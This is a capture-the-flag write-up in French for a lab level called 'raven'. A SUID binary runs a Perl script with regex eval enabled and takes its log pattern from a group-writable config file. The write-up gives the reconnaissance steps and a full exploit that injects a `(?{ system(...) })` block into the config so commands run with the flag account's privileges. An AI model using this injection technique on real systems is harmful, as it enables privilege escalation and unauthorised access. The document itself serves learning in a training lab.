# Level06 — raven : exécution de code via regex Perl (use re 'eval')

## Vulnérabilité
Le binaire SUID /opt/snowcrash/level06/raven (tourne en flag06) exécute
`perl /opt/snowcrash/level06/raven.pl`. Le script Perl active `use re 'eval'`
(ligne 33), ce qui autorise les blocs `(?{ code })` dans les regex. Or le motif
$CONFIG{loglevel_pattern}, utilisé en `$line =~ /$pattern/` (ligne 300), est
surchargeable via le fichier de config /etc/raven/raven.conf, writable par le
groupe `raven` (dont level06 est membre). → on injecte `(?{ system(...) })`
dans le motif : le code s'exécute en tant que flag06.

## Étapes
1. `id` → groupe `raven` ; README "Nothing passes through the Raven unread".
2. `ls -la /opt/snowcrash/level06/` → raven (SUID, -r-sr-x---) + raven.pl
   (groupe raven, lisible). `strings raven` → execl /usr/bin/perl raven.pl.
3. Lecture de raven.pl : `use re 'eval'` + loglevel_pattern (surchargeable config)
   utilisé comme regex. Tous les open sont en 3-arg (pas d'injection ailleurs).
4. `ls -l /etc/raven/raven.conf` → -rw-rw-r-- root raven → writable par moi.

## Exploit
mkdir -p /tmp/rlogs ; echo "INFO: x" > /tmp/rlogs/app.log
cat > /etc/raven/raven.conf << 'EOF'
log_dir = /tmp/rlogs
retention_days = 99999
min_size = 0
loglevel_pattern = (?{ system("cp /home/flag06/.flag /tmp/flag06.txt; chmod 644 /tmp/flag06.txt") })
EOF
/opt/snowcrash/level06/raven
cat /tmp/flag06.txt
# log_dir pointé sur mon dossier => raven traite mon fichier et évalue le motif.